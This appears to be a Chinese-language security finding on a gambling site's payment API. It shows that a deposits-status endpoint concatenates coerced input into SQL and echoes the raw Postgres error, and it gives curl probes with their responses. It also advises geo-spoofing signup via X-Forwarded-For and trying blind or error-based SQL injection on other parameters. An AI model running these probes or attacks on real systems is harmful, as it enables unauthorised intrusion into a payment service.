# dinerosweeps 玩家端 payment 网关 deposits status —— 未参数化 SQL 的报错回显（info-leak, low）

## 结论
`GET https://api.dinerosweeps.com/api/v1/payment/gateway/deposits/{id}/status` 的路径参数
`id` 经 `Number()` 强转后**字符串拼接**进 SQL。非数字输入变成 `NaN`，拼出的 SQL 里
`nan` 作为未加引号的标识符被 Postgres 解析失败：

```
column "nan" does not exist
```

服务端把该 Postgres 原生错误原样放进 JSON 信封返回（HTTP 500），泄露：

- 数据库为 **PostgreSQL**；
- 查询是**列名裸拼、未参数化**；
- 后端实现栈为 **Node/Express 风格** `{data, errors:[{name,message,explanation,code}]}`。

因为所有可注入字符都被 `Number()` 转成 `NaN`，**当前不构成 SQL 注入**，定级 low 信息泄露。
唯一价值在于证明该查询未参数化，可据此在同库其他接受字符串的分支上优先试注入。

## 前置条件
- 任一有效玩家 accessToken（`Authorization: Bearer <JWT>`）。
- 无账号时：用 `X-Forwarded-For` 伪造美国 IP 自助注册 + 邮箱验证（同目标 auth-bypass 条目）。
- 请求头 `Origin: https://dinerosweeps.com`。
- 直连：`curl --noproxy '*'`（有系统代理时必须，否则 502/空体会污染判定）。

## 三态对照（必须齐全才算定性）

### 1) 基线：数字 id 走正常查询
```bash
curl -sS --noproxy '*' -i \
  'https://api.dinerosweeps.com/api/v1/payment/gateway/deposits/1/status' \
  -H 'Authorization: Bearer <PLAYER_JWT>' \
  -H 'Origin: https://dinerosweeps.com'
```
```http
HTTP/2 400
{"data":{},"errors":[{"name":"BadRequest","message":"Payment not found","code":4000}]}
```

### 2) 主判据：非数字 id → NaN 拼入 SQL
```bash
curl -sS --noproxy '*' -i \
  'https://api.dinerosweeps.com/api/v1/payment/gateway/deposits/abc/status' \
  -H 'Authorization: Bearer <PLAYER_JWT>' \
  -H 'Origin: https://dinerosweeps.com'
```
```http
HTTP/2 500
{"data":{},"errors":[{"name":"InternalError","message":"column \"nan\" does not exist","explanation":"column \"nan\" does not exist","code":5000}]}
```

### 3) 反证：注入串同样被强转
```bash
curl -sS --noproxy '*' -g -i \
  'https://api.dinerosweeps.com/api/v1/payment/gateway/deposits/1%20AND%201=1/status' \
  -H 'Authorization: Bearer <PLAYER_JWT>' \
  -H 'Origin: https://dinerosweeps.com'
```
```http
HTTP/2 500
{"errors":[{"name":"InternalError","message":"column \"nan\" does not exist"}]}
```
→ 与 2) 完全一致，证明 `Number()` 把 `1 AND 1=1` 也变成了 `NaN`，**不可注入**。

## 判据速查
| 输入 | 期望 | 说明 |
|---|---|---|
| `/1/status` | 400 Payment not found (4000) | 路由通、鉴权过、正常查询 |
| `/abc/status` | 500 column "nan" does not exist (5000) | **命中**：未参数化 + 错误回显 |
| `/1%20AND%201=1/status` | 500 同 2) | 确认强转，排除 SQLi |

## 失败时的常见原因
- **401/403 或 CDN 拦截页**：缺 Bearer / 缺 Origin / 出口被 GEO 拦。
- **404**：接口前缀变更，重新核对 `/api/v1/payment/gateway/deposits/{id}/status`。
- **400 Payment not found**：输入被解析成有限数字，不是真正的非数字串。
- **502 / 空响应体**：本机系统代理未绕过（加 `--noproxy '*'`）。

## 后续方向
同一套 `Number()`+拼接写法若在其他查询处接受字符串（订单号 orderNo、通道名 channel、
状态枚举 status），那里可直接上布尔盲注或报错注入；本接口仅用于指纹识别。
